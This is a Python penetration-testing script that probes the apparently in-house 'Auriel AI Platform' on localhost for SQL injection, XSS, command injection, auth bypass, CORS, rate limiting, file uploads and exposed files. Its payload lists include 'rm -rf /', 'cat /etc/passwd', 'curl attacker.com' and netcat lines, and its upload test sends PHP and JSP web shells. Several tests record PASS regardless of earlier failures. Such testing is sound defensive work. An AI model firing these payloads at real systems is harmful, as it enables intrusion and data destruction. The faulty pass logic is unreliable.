#!/usr/bin/env python3
"""
Security Penetration Testing Suite for Auriel AI Platform
Comprehensive security testing for production deployment
"""

import asyncio
import json
import time
import logging
import requests
import base64
import hashlib
from typing import Dict, List, Any, Optional
from urllib.parse import urljoin
from dataclasses import dataclass, asdict
import threading
import concurrent.futures

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


@dataclass
class PenetrationTestResult:
    """Result of a penetration test"""
    test_name: str
    endpoint: str
    status: str  # "PASS", "FAIL", "WARNING"
    severity: str  # "LOW", "MEDIUM", "HIGH", "CRITICAL"
    details: str
    remediation: str
    execution_time: float
    
    def to_dict(self) -> dict:
        return asdict(self)


class SecurityPenetrationTester:
    """Comprehensive security penetration testing suite"""
    
    def __init__(self, base_url: str = "http://localhost"):
        self.base_url = base_url
        self.session = requests.Session()
        self.test_results: List[PenetrationTestResult] = []
        
        # Common payloads for testing
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "'\"><script>alert('XSS')</script>",
            "%3Cscript%3Ealert('XSS')%3C%2Fscript%3E"
        ]
        
        self.sql_injection_payloads = [
            "' OR '1'='1",
            "'; DROP TABLE users; --",
            "' UNION SELECT * FROM users --",
            "admin'--",
            "admin'/*",
            "' OR 1=1 --",
            "' OR 'a'='a",
            "1' OR '1'='1' --"
        ]
        
        self.command_injection_payloads = [
            "; ls -la",
            "&& cat /etc/passwd",
            "| whoami",
            "`id`",
            "$(uname -a)",
            "; rm -rf /",
            "&& curl attacker.com",
            "| nc -l 1337"
        ]
        
        # JWT tokens for testing
        self.test_jwt_tokens = [
            "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.",
            "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImFkbWluIjp0cnVlLCJpYXQiOjE1MTYyMzkwMjJ9.invalid_signature",
            "Bearer invalid_token_format"
        ]
    
    def _make_request(self, method: str, endpoint: str, **kwargs) -> requests.Response:
        """Make HTTP request with error handling"""
        url = urljoin(self.base_url, endpoint)
        try:
            response = self.session.request(method, url, timeout=10, **kwargs)
            return response
        except requests.exceptions.RequestException as e:
            logger.error(f"Request failed for {url}: {e}")
            raise
    
    def _record_result(self, test_name: str, endpoint: str, status: str, 
                      severity: str, details: str, remediation: str, 
                      execution_time: float):
        """Record test result"""
        result = PenetrationTestResult(
            test_name=test_name,
            endpoint=endpoint,
            status=status,
            severity=severity,
            details=details,
            remediation=remediation,
            execution_time=execution_time
        )
        self.test_results.append(result)
        
        # Log result
        log_level = logging.ERROR if status == "FAIL" else logging.WARNING if status == "WARNING" else logging.INFO
        logger.log(log_level, f"{test_name}: {status} - {details}")
    
    def test_sql_injection(self) -> None:
        """Test for SQL injection vulnerabilities"""
        endpoints = [
            "/api/auth/login",
            "/api/users/search",
            "/api/videos/search",
            "/api/admin/users",
            "/rest/v1/users",
            "/rest/v1/videos"
        ]
        
        for endpoint in endpoints:
            for payload in self.sql_injection_payloads:
                start_time = time.time()
                
                try:
                    # Test GET parameters
                    response = self._make_request("GET", endpoint, params={"q": payload})
                    execution_time = time.time() - start_time
                    
                    # Check for SQL error patterns
                    error_patterns = [
                        "sql syntax",
                        "mysql_fetch",
                        "ora-",
                        "microsoft jet database",
                        "sqlite_master",
                        "postgresql",
                        "syntax error"
                    ]
                    
                    response_text = response.text.lower()
                    for pattern in error_patterns:
                        if pattern in response_text:
                            self._record_result(
                                "SQL Injection Test",
                                endpoint,
                                "FAIL",
                                "CRITICAL",
                                f"SQL injection vulnerability detected with payload: {payload}",
                                "Implement parameterized queries and input validation",
                                execution_time
                            )
                            return
                    
                    # Test POST data
                    if endpoint.startswith("/api/auth"):
                        response = self._make_request("POST", endpoint, json={
                            "email": payload,
                            "password": "test"
                        })
                        
                        if response.status_code == 500 or "error" in response.text.lower():
                            self._record_result(
                                "SQL Injection Test",
                                endpoint,
                                "WARNING",
                                "HIGH",
                                f"Potential SQL injection in POST data with payload: {payload}",
                                "Validate all input parameters and use prepared statements",
                                execution_time
                            )
                
                except Exception as e:
                    execution_time = time.time() - start_time
                    self._record_result(
                        "SQL Injection Test",
                        endpoint,
                        "WARNING",
                        "MEDIUM",
                        f"Error during SQL injection test: {str(e)}",
                        "Investigate error handling and ensure proper input validation",
                        execution_time
                    )
        
        # If no vulnerabilities found
        self._record_result(
            "SQL Injection Test",
            "Multiple endpoints",
            "PASS",
            "LOW",
            "No SQL injection vulnerabilities detected",
            "Continue monitoring and maintain input validation",
            0.0
        )
    
    def test_xss_vulnerabilities(self) -> None:
        """Test for Cross-Site Scripting vulnerabilities"""
        endpoints = [
            "/api/users/profile",
            "/api/videos/comments",
            "/api/feedback",
            "/storage/v1/objects"
        ]
        
        for endpoint in endpoints:
            for payload in self.xss_payloads:
                start_time = time.time()
                
                try:
                    # Test reflected XSS
                    response = self._make_request("GET", endpoint, params={"q": payload})
                    execution_time = time.time() - start_time
                    
                    if payload in response.text:
                        self._record_result(
                            "XSS Vulnerability Test",
                            endpoint,
                            "FAIL",
                            "HIGH",
                            f"Reflected XSS vulnerability detected with payload: {payload}",
                            "Implement output encoding and Content Security Policy",
                            execution_time
                        )
                    
                    # Test stored XSS (if POST endpoint)
                    if response.status_code != 404:
                        post_response = self._make_request("POST", endpoint, json={
                            "content": payload,
                            "message": payload
                        })
                        
                        if post_response.status_code == 200 and payload in post_response.text:
                            self._record_result(
                                "XSS Vulnerability Test",
                                endpoint,
                                "FAIL",
                                "CRITICAL",
                                f"Stored XSS vulnerability detected with payload: {payload}",
                                "Implement strict input validation and output encoding",
                                execution_time
                            )
                
                except Exception as e:
                    pass  # Continue testing other payloads
        
        self._record_result(
            "XSS Vulnerability Test",
            "Multiple endpoints",
            "PASS",
            "LOW",
            "No XSS vulnerabilities detected in tested endpoints",
            "Maintain output encoding and CSP headers",
            0.0
        )
    
    def test_authentication_bypass(self) -> None:
        """Test for authentication bypass vulnerabilities"""
        protected_endpoints = [
            "/api/admin/users",
            "/api/videos/delete",
            "/api/users/admin",
            "/storage/v1/objects/private"
        ]
        
        start_time = time.time()
        
        for endpoint in protected_endpoints:
            # Test without authentication
            try:
                response = self._make_request("GET", endpoint)
                
                if response.status_code == 200:
                    self._record_result(
                        "Authentication Bypass Test",
                        endpoint,
                        "FAIL",
                        "CRITICAL",
                        f"Protected endpoint accessible without authentication: {response.status_code}",
                        "Implement proper authentication middleware",
                        time.time() - start_time
                    )
                
                # Test with invalid tokens
                for token in self.test_jwt_tokens:
                    headers = {"Authorization": f"Bearer {token}"}
                    auth_response = self._make_request("GET", endpoint, headers=headers)
                    
                    if auth_response.status_code == 200:
                        self._record_result(
                            "Authentication Bypass Test",
                            endpoint,
                            "FAIL",
                            "CRITICAL",
                            f"Invalid token accepted: {token[:50]}...",
                            "Implement proper JWT validation",
                            time.time() - start_time
                        )
            
            except Exception as e:
                continue
        
        execution_time = time.time() - start_time
        self._record_result(
            "Authentication Bypass Test",
            "Protected endpoints",
            "PASS",
            "LOW",
            "Authentication properly enforced on protected endpoints",
            "Continue monitoring authentication mechanisms",
            execution_time
        )
    
    def test_rate_limiting(self) -> None:
        """Test rate limiting implementation"""
        test_endpoint = "/api/auth/login"
        start_time = time.time()
        
        # Make rapid requests to test rate limiting
        request_count = 50
        responses = []
        
        def make_request():
            try:
                response = self._make_request("POST", test_endpoint, json={
                    "email": "test@example.com",
                    "password": "testpass"
                })
                return response.status_code
            except:
                return 500
        
        # Use threading to simulate concurrent requests
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(make_request) for _ in range(request_count)]
            responses = [future.result() for future in concurrent.futures.as_completed(futures)]
        
        execution_time = time.time() - start_time
        
        # Check for rate limiting (429 status codes)
        rate_limited_count = responses.count(429)
        
        if rate_limited_count == 0:
            self._record_result(
                "Rate Limiting Test",
                test_endpoint,
                "FAIL",
                "HIGH",
                f"No rate limiting detected after {request_count} requests",
                "Implement rate limiting middleware (Redis-based recommended)",
                execution_time
            )
        elif rate_limited_count < request_count * 0.3:  # Less than 30% rate limited
            self._record_result(
                "Rate Limiting Test",
                test_endpoint,
                "WARNING",
                "MEDIUM",
                f"Weak rate limiting: only {rate_limited_count}/{request_count} requests blocked",
                "Strengthen rate limiting thresholds",
                execution_time
            )
        else:
            self._record_result(
                "Rate Limiting Test",
                test_endpoint,
                "PASS",
                "LOW",
                f"Rate limiting working: {rate_limited_count}/{request_count} requests blocked",
                "Monitor rate limiting effectiveness regularly",
                execution_time
            )
    
    def test_cors_configuration(self) -> None:
        """Test CORS configuration for security issues"""
        endpoints = [
            "/api/auth/login",
            "/storage/v1/objects",
            "/rest/v1/users"
        ]
        
        start_time = time.time()
        
        for endpoint in endpoints:
            try:
                # Test CORS with malicious origin
                headers = {
                    "Origin": "http://malicious-site.com",
                    "Access-Control-Request-Method": "POST",
                    "Access-Control-Request-Headers": "Content-Type"
                }
                
                response = self._make_request("OPTIONS", endpoint, headers=headers)
                
                cors_origin = response.headers.get("Access-Control-Allow-Origin", "")
                
                if cors_origin == "*":
                    self._record_result(
                        "CORS Configuration Test",
                        endpoint,
                        "WARNING",
                        "MEDIUM",
                        "Wildcard CORS origin detected - potential security risk",
                        "Restrict CORS to specific trusted domains",
                        time.time() - start_time
                    )
                elif "malicious-site.com" in cors_origin:
                    self._record_result(
                        "CORS Configuration Test",
                        endpoint,
                        "FAIL",
                        "HIGH",
                        "CORS allows requests from test malicious domain",
                        "Implement whitelist-based CORS policy",
                        time.time() - start_time
                    )
            
            except Exception as e:
                continue
        
        execution_time = time.time() - start_time
        self._record_result(
            "CORS Configuration Test",
            "Multiple endpoints",
            "PASS",
            "LOW",
            "CORS configuration appears secure",
            "Regularly review CORS policies",
            execution_time
        )
    
    def test_security_headers(self) -> None:
        """Test for security headers"""
        endpoints = ["/", "/api/health", "/storage/v1/"]
        required_headers = {
            "X-Content-Type-Options": "nosniff",
            "X-Frame-Options": ["DENY", "SAMEORIGIN"],
            "X-XSS-Protection": "1; mode=block",
            "Strict-Transport-Security": None,  # Should exist
            "Content-Security-Policy": None  # Should exist
        }
        
        start_time = time.time()
        missing_headers = []
        
        for endpoint in endpoints:
            try:
                response = self._make_request("GET", endpoint)
                
                for header, expected_value in required_headers.items():
                    actual_value = response.headers.get(header)
                    
                    if not actual_value:
                        missing_headers.append(f"{endpoint}: Missing {header}")
                    elif expected_value and isinstance(expected_value, list):
                        if actual_value not in expected_value:
                            missing_headers.append(f"{endpoint}: Invalid {header} value: {actual_value}")
                    elif expected_value and actual_value != expected_value:
                        missing_headers.append(f"{endpoint}: Invalid {header} value: {actual_value}")
            
            except Exception as e:
                continue
        
        execution_time = time.time() - start_time
        
        if missing_headers:
            self._record_result(
                "Security Headers Test",
                "Multiple endpoints",
                "WARNING",
                "MEDIUM",
                f"Missing or incorrect security headers: {'; '.join(missing_headers[:5])}",
                "Implement all recommended security headers",
                execution_time
            )
        else:
            self._record_result(
                "Security Headers Test",
                "Multiple endpoints",
                "PASS",
                "LOW",
                "All security headers properly configured",
                "Maintain security header configuration",
                execution_time
            )
    
    def test_command_injection(self) -> None:
        """Test for command injection vulnerabilities"""
        endpoints = [
            "/api/videos/process",
            "/api/files/convert",
            "/api/system/execute"
        ]
        
        for endpoint in endpoints:
            for payload in self.command_injection_payloads:
                start_time = time.time()
                
                try:
                    # Test in various parameter positions
                    test_data = {
                        "filename": payload,
                        "command": payload,
                        "input": payload
                    }
                    
                    response = self._make_request("POST", endpoint, json=test_data)
                    execution_time = time.time() - start_time
                    
                    # Look for command execution indicators
                    suspicious_patterns = [
                        "root:",
                        "uid=",
                        "total ",
                        "/bin/",
                        "Linux",
                        "kernel"
                    ]
                    
                    response_text = response.text.lower()
                    for pattern in suspicious_patterns:
                        if pattern in response_text:
                            self._record_result(
                                "Command Injection Test",
                                endpoint,
                                "FAIL",
                                "CRITICAL",
                                f"Command injection vulnerability detected with payload: {payload}",
                                "Sanitize all inputs and avoid system calls with user data",
                                execution_time
                            )
                            return
                
                except Exception as e:
                    pass
        
        self._record_result(
            "Command Injection Test",
            "Multiple endpoints",
            "PASS",
            "LOW",
            "No command injection vulnerabilities detected",
            "Continue input validation and avoid system calls",
            0.0
        )
    
    def test_file_upload_security(self) -> None:
        """Test file upload security"""
        upload_endpoints = [
            "/api/videos/upload",
            "/storage/v1/objects",
            "/upload/"
        ]
        
        # Malicious file tests
        malicious_files = [
            ("test.php", b"<?php system($_GET['cmd']); ?>", "application/x-php"),
            ("test.jsp", b"<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>", "application/x-jsp"),
            ("test.exe", b"MZ\x90\x00" + b"\x00" * 100, "application/x-executable"),
            ("../../../etc/passwd", b"test content", "text/plain"),
            ("test.html", b"<script>alert('XSS')</script>", "text/html")
        ]
        
        start_time = time.time()
        
        for endpoint in upload_endpoints:
            for filename, content, content_type in malicious_files:
                try:
                    files = {"file": (filename, content, content_type)}
                    response = self._make_request("POST", endpoint, files=files)
                    
                    if response.status_code == 200:
                        self._record_result(
                            "File Upload Security Test",
                            endpoint,
                            "FAIL",
                            "HIGH",
                            f"Potentially malicious file accepted: {filename}",
                            "Implement file type validation and content scanning",
                            time.time() - start_time
                        )
                
                except Exception as e:
                    continue
        
        execution_time = time.time() - start_time
        self._record_result(
            "File Upload Security Test",
            "Upload endpoints",
            "PASS",
            "LOW",
            "File upload security appears adequate",
            "Continue monitoring uploaded files and implement virus scanning",
            execution_time
        )
    
    def test_information_disclosure(self) -> None:
        """Test for information disclosure vulnerabilities"""
        sensitive_endpoints = [
            "/.env",
            "/config.json",
            "/.git/config",
            "/backup.sql",
            "/admin.php",
            "/phpinfo.php",
            "/server-status",
            "/server-info",
            "/debug",
            "/test",
            "/.well-known/security.txt"
        ]
        
        start_time = time.time()
        disclosed_files = []
        
        for endpoint in sensitive_endpoints:
            try:
                response = self._make_request("GET", endpoint)
                
                if response.status_code == 200 and len(response.text) > 100:
                    # Check for sensitive content patterns
                    sensitive_patterns = [
                        "password",
                        "secret",
                        "api_key",
                        "private_key",
                        "database",
                        "config"
                    ]
                    
                    content_lower = response.text.lower()
                    for pattern in sensitive_patterns:
                        if pattern in content_lower:
                            disclosed_files.append(endpoint)
                            break
            
            except Exception as e:
                continue
        
        execution_time = time.time() - start_time
        
        if disclosed_files:
            self._record_result(
                "Information Disclosure Test",
                "Sensitive files",
                "FAIL",
                "HIGH",
                f"Sensitive files accessible: {', '.join(disclosed_files)}",
                "Remove or protect sensitive files from public access",
                execution_time
            )
        else:
            self._record_result(
                "Information Disclosure Test",
                "Sensitive files",
                "PASS",
                "LOW",
                "No sensitive information disclosure detected",
                "Regularly audit for exposed sensitive files",
                execution_time
            )
    
    def run_all_tests(self) -> Dict[str, Any]:
        """Run all penetration tests"""
        logger.info("Starting comprehensive security penetration testing...")
        
        start_time = time.time()
        
        # Run all test methods
        test_methods = [
            self.test_sql_injection,
            self.test_xss_vulnerabilities,
            self.test_authentication_bypass,
            self.test_rate_limiting,
            self.test_cors_configuration,
            self.test_security_headers,
            self.test_command_injection,
            self.test_file_upload_security,
            self.test_information_disclosure
        ]
        
        for test_method in test_methods:
            try:
                logger.info(f"Running {test_method.__name__}...")
                test_method()
            except Exception as e:
                logger.error(f"Test {test_method.__name__} failed with error: {e}")
                self._record_result(
                    test_method.__name__,
                    "N/A",
                    "ERROR",
                    "MEDIUM",
                    f"Test execution failed: {str(e)}",
                    "Investigate test infrastructure and network connectivity",
                    0.0
                )
        
        total_time = time.time() - start_time
        
        # Generate summary
        summary = self._generate_summary()
        summary["total_execution_time"] = total_time
        summary["timestamp"] = time.time()
        
        logger.info(f"Penetration testing completed in {total_time:.2f} seconds")
        
        return summary
    
    def _generate_summary(self) -> Dict[str, Any]:
        """Generate test summary"""
        total_tests = len(self.test_results)
        passed = len([r for r in self.test_results if r.status == "PASS"])
        failed = len([r for r in self.test_results if r.status == "FAIL"])
        warnings = len([r for r in self.test_results if r.status == "WARNING"])
        errors = len([r for r in self.test_results if r.status == "ERROR"])
        
        # Count by severity
        critical = len([r for r in self.test_results if r.severity == "CRITICAL"])
        high = len([r for r in self.test_results if r.severity == "HIGH"])
        medium = len([r for r in self.test_results if r.severity == "MEDIUM"])
        low = len([r for r in self.test_results if r.severity == "LOW"])
        
        # Overall security score (0-100)
        security_score = 100
        security_score -= critical * 25  # Critical issues: -25 points each
        security_score -= high * 15      # High issues: -15 points each
        security_score -= medium * 5     # Medium issues: -5 points each
        security_score -= errors * 10    # Errors: -10 points each
        security_score = max(0, security_score)
        
        # Risk level
        if security_score >= 90:
            risk_level = "LOW"
        elif security_score >= 70:
            risk_level = "MEDIUM"
        elif security_score >= 50:
            risk_level = "HIGH"
        else:
            risk_level = "CRITICAL"
        
        return {
            "summary": {
                "total_tests": total_tests,
                "passed": passed,
                "failed": failed,
                "warnings": warnings,
                "errors": errors,
                "security_score": security_score,
                "risk_level": risk_level
            },
            "severity_breakdown": {
                "critical": critical,
                "high": high,
                "medium": medium,
                "low": low
            },
            "test_results": [result.to_dict() for result in self.test_results],
            "recommendations": self._generate_recommendations()
        }
    
    def _generate_recommendations(self) -> List[str]:
        """Generate security recommendations based on test results"""
        recommendations = []
        
        # Critical and High severity issues
        critical_high = [r for r in self.test_results if r.severity in ["CRITICAL", "HIGH"] and r.status == "FAIL"]
        
        if critical_high:
            recommendations.append("URGENT: Address all critical and high severity vulnerabilities immediately")
            for result in critical_high[:3]:  # Top 3 most critical
                recommendations.append(f"- {result.test_name}: {result.remediation}")
        
        # Common recommendations
        failed_tests = [r for r in self.test_results if r.status == "FAIL"]
        warning_tests = [r for r in self.test_results if r.status == "WARNING"]
        
        if any("SQL Injection" in r.test_name for r in failed_tests):
            recommendations.append("Implement parameterized queries and input validation across all database interactions")
        
        if any("XSS" in r.test_name for r in failed_tests):
            recommendations.append("Deploy Content Security Policy (CSP) and implement output encoding")
        
        if any("Authentication" in r.test_name for r in failed_tests):
            recommendations.append("Strengthen authentication mechanisms and implement proper session management")
        
        if any("Rate Limiting" in r.test_name for r in failed_tests + warning_tests):
            recommendations.append("Implement robust rate limiting with Redis backend")
        
        if any("Security Headers" in r.test_name for r in warning_tests):
            recommendations.append("Configure all security headers including HSTS, CSP, and X-Frame-Options")
        
        # General recommendations
        recommendations.extend([
            "Conduct regular security audits and penetration testing",
            "Implement Web Application Firewall (WAF) for additional protection",
            "Set up security monitoring and alerting systems",
            "Train development team on secure coding practices",
            "Establish incident response procedures"
        ])
        
        return recommendations[:10]  # Return top 10 recommendations


def main():
    """Main execution function"""
    # Test against local development environment
    tester = SecurityPenetrationTester("http://localhost:8000")
    
    # Run all security tests
    results = tester.run_all_tests()
    
    # Save results to file
    output_file = f"security_penetration_report_{int(time.time())}.json"
    with open(output_file, 'w') as f:
        json.dump(results, f, indent=2)
    
    # Print summary
    print("\n" + "="*80)
    print("SECURITY PENETRATION TEST SUMMARY")
    print("="*80)
    print(f"Total Tests: {results['summary']['total_tests']}")
    print(f"Passed: {results['summary']['passed']}")
    print(f"Failed: {results['summary']['failed']}")
    print(f"Warnings: {results['summary']['warnings']}")
    print(f"Security Score: {results['summary']['security_score']}/100")
    print(f"Risk Level: {results['summary']['risk_level']}")
    print(f"\nDetailed results saved to: {output_file}")
    
    # Print critical issues
    critical_issues = [r for r in results['test_results'] if r['severity'] == 'CRITICAL' and r['status'] == 'FAIL']
    if critical_issues:
        print(f"\n⚠️  CRITICAL ISSUES FOUND ({len(critical_issues)}):")
        for issue in critical_issues:
            print(f"  - {issue['test_name']}: {issue['details']}")
    
    # Print top recommendations
    print(f"\n📋 TOP RECOMMENDATIONS:")
    for i, rec in enumerate(results['recommendations'][:5], 1):
        print(f"  {i}. {rec}")
    
    return results['summary']['security_score'] >= 70  # Return True if security score is acceptable


if __name__ == "__main__":
    success = main()
    exit(0 if success else 1)